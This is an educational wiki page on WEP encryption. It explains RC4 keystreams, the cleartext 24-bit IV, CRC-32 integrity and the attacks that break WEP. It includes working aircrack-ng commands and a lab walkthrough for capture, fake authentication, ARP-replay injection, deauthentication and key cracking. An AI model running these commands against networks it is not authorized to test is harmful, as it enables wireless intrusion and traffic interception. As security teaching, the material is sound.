# WEP Encryption Mechanism

Wired Equivalent Privacy (WEP) was the original 802.11 confidentiality scheme, built on the RC4 stream cipher, and is now considered fundamentally and irreparably broken.

## Overview

WEP was ratified in 1997 as part of the original IEEE 802.11 standard with the goal of providing confidentiality "equivalent" to a wired LAN. It encrypts each frame using the RC4 stream cipher keyed by a static shared secret concatenated with a per-packet Initialization Vector (IV), and protects integrity with a CRC-32 checksum called the Integrity Check Value (ICV).

- Two key lengths were deployed: **WEP-40** (40-bit key + 24-bit IV = "64-bit") and **WEP-104** (104-bit key + 24-bit IV = "128-bit").
- The secret key is **static** and shared by every device on the network — it never changes on its own.
- WEP is fully broken: a key can be recovered in minutes regardless of key length or password complexity.

> Warning: WEP must never be used on any production network. It is presented here only to understand the mechanism and why it fails.

## Theory

WEP relies on three primitives: the RC4 stream cipher for confidentiality, a 24-bit IV to vary the keystream per packet, and CRC-32 for integrity.

### RC4 stream cipher

RC4 is a symmetric stream cipher that takes a seed key and produces a pseudo-random **keystream** of arbitrary length. Encryption is a simple XOR of plaintext with keystream:

```text
ciphertext = plaintext XOR RC4(seed)
```

Because XOR is its own inverse, the receiver regenerates the identical keystream from the same seed and XORs it back to recover the plaintext. The security of any stream cipher depends on **never reusing the same keystream** for two different plaintexts.

### The seed: IV concatenated with the key

WEP does not feed the RC4 cipher the shared key directly. Instead it prepends a 24-bit IV to the shared secret to form the per-packet seed:

```text
seed      = IV || K            (IV is 24 bits, K is the 40- or 104-bit key)
keystream = RC4(IV || K)
```

The IV is transmitted **in cleartext** in each frame header so the receiver can reconstruct the seed. This design decision — a tiny 24-bit IV placed under attacker observation — is the root of WEP's failure.

### CRC-32 ICV

For integrity, WEP appends a CRC-32 checksum (the ICV) over the plaintext, then encrypts the plaintext and ICV together:

```text
ICV        = CRC32(plaintext)
ciphertext = (plaintext || ICV) XOR RC4(IV || K)
```

CRC-32 is a **linear, unkeyed** error-detection code. It was designed to catch transmission noise, not malicious tampering, and this choice enables bit-flipping attacks.

## How It Works

The full WEP frame encryption and decryption cycle proceeds as follows.

### Encryption (sender)

1. Pick a 24-bit IV (often a counter or a random value).
2. Compute `ICV = CRC32(plaintext)`.
3. Form the seed `IV || K` and generate the keystream `RC4(IV || K)`.
4. XOR the keystream over `plaintext || ICV` to produce the ciphertext.
5. Transmit the **cleartext IV** followed by the ciphertext (plus a key ID byte).

### Decryption (receiver)

1. Read the cleartext IV from the frame.
2. Reconstruct the seed `IV || K` (the receiver already knows the static key `K`).
3. Regenerate `RC4(IV || K)` and XOR it against the ciphertext to recover `plaintext || ICV`.
4. Recompute `CRC32(plaintext)` and compare it to the received ICV; accept the frame only if they match.

### Why WEP is fundamentally broken

- **IV reuse (keystream collisions):** With only 24 bits, there are ~16.7 million possible IVs. On a busy network the same IV recurs within hours (the birthday bound means collisions appear far sooner). Two frames sharing an IV share the same keystream, so `C1 XOR C2 = P1 XOR P2` — the keystream cancels out and the attacker recovers plaintext relationships without ever knowing the key.
- **Weak-key / FMS and PTW attacks:** Because the IV is prepended to the key and sent in the clear, certain IV values leak statistical information about the key bytes through the RC4 key-scheduling algorithm. The Fluhrer-Mantin-Shamir (FMS) attack and the later, far more efficient Pyshkin-Tews-Weinmann (PTW) attack exploit this to recover the key from a few tens of thousands of captured frames — **independent of key length**.
- **No replay protection:** WEP has no sequence number or nonce tracking. A captured encrypted frame can be replayed verbatim, and the AP will accept it. Attackers weaponize this to inject ARP requests and force the AP to generate huge volumes of fresh IVs on demand, collecting the traffic needed to crack the key in minutes.
- **Malleable integrity (weak ICV):** CRC-32 is linear with respect to XOR, so an attacker can flip chosen bits in the ciphertext and adjust the ICV to keep it valid — tampering with a frame without knowing the key. This also enables the "chop-chop" and fragmentation attacks that recover keystream one byte at a time.
- **Static, shared key:** Every user shares one key that rarely rotates, so a single compromise exposes all traffic, past and future.

## Commands

The `aircrack-ng` suite is the canonical toolkit for demonstrating WEP's collapse in a lab.

```bash
# Put the adapter into monitor mode
sudo airmon-ng start wlan0

# Capture traffic and IVs from the target AP into a .cap file
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wepcap wlan0mon

# Speed up IV collection with an ARP-replay injection attack
sudo aireplay-ng -3 -b AA:BB:CC:DD:EE:FF -h <your-mac> wlan0mon

# Crack the key once enough IVs are captured (PTW attack, the default)
aircrack-ng -z wepcap-01.cap
```

> Tip: The PTW attack typically succeeds with 20,000-40,000 captured data frames (IVs) for a 104-bit key. ARP replay generates that volume in minutes.

## Example / Lab Walkthrough

A minimal end-to-end WEP crack against a lab AP you own.

1. **Set up the target.** Configure a spare router with WEP-104 and a random key. This is legal only on hardware you control.
2. **Enable monitor mode.** `sudo airmon-ng start wlan0` creates `wlan0mon`.
3. **Locate the AP.** Run `sudo airodump-ng wlan0mon`, note the target BSSID, channel, and a connected client's MAC.
4. **Start focused capture.** `sudo airodump-ng -c <ch> --bssid <bssid> -w wepcap wlan0mon`. Watch the `#Data` column — this counts captured IVs.
5. **Accelerate with injection.** Fake-authenticate, then run ARP replay:
   ```bash
   sudo aireplay-ng -1 0 -a <bssid> -h <your-mac> wlan0mon
   sudo aireplay-ng -3 -b <bssid> -h <your-mac> wlan0mon
   ```
   The `#Data` count climbs rapidly.
6. **Crack.** When `#Data` passes ~25,000, run `aircrack-ng -z wepcap-01.cap`. The key appears as `KEY FOUND! [ AA:BB:CC:DD:... ]`.

The lesson: no password strength setting can save WEP — the weakness is structural, not a matter of a guessable key.

## Best Practices

WEP has no safe configuration; the only correct guidance is to eliminate it.

- **Disable WEP entirely** on every AP and migrate to WPA2-AES or WPA3.
- **Replace legacy hardware** that only supports WEP; IoT and industrial devices are common offenders.
- **Scan for WEP networks** during audits — their mere presence is a critical finding.
- **Segregate** any device that genuinely cannot be upgraded onto an isolated VLAN with no access to sensitive resources, and treat that link as untrusted.

## Security Considerations

- WEP provides **no meaningful confidentiality, integrity, or authentication**. Assume all WEP traffic is fully readable and modifiable by anyone in range.
- Cracking WEP is fast enough (minutes) that it is trivially performed opportunistically; discovery of a WEP SSID during a war-drive is effectively discovery of an open network.
- Shared Key Authentication (see [Wireless Authentication](Wireless-Authentication.md)) actually makes WEP *weaker*, because the plaintext/ciphertext challenge pair hands the attacker keystream directly.
- Only ever attack WEP networks you own or have explicit written authorization to test.

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `#Data` count stays near zero | Little client traffic; injection not working | Verify fake auth succeeded; ensure the AP sees your MAC; try a real client's traffic |
| ARP replay captures no ARP | No ARP on the wire yet | Deauth a client to force it to re-ARP, then replay |
| `aircrack-ng` says "not enough IVs" | Too few unique IVs captured | Keep capturing/injecting until `#Data` exceeds ~25,000 for 104-bit |
| Injection fails outright | Adapter/driver lacks injection support | Use an injection-capable chipset (e.g., Atheros); test with `aireplay-ng --test` |
| Wrong key recovered | Mixed captures from multiple keys/APs | Filter capture strictly by `--bssid` |

## References

- IEEE 802.11-1997 — original standard defining WEP.
- Fluhrer, Mantin, Shamir (2001) — "Weaknesses in the Key Scheduling Algorithm of RC4" (the FMS attack).
- Tews, Weinmann, Pyshkin (2007) — "Breaking 104 bit WEP in less than 60 seconds" (the PTW attack).
- Aircrack-ng documentation — https://www.aircrack-ng.org/

## Related

- [Wireless Encryption & Authentication](Readme.md) — module index for this topic
- [WiFi Encryption Protocols](WiFi-Encryption-Protocols.md) — where WEP sits among WEP/WPA/WPA2/WPA3
- [WPA Encryption (TKIP)](WPA-Encryption-TKIP.md) — the bridge fix that replaced WEP
- [Wireless Authentication](Wireless-Authentication.md) — Open vs Shared Key auth and why Shared Key weakens WEP
- [WEP Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — hands-on exploitation of the weaknesses described here
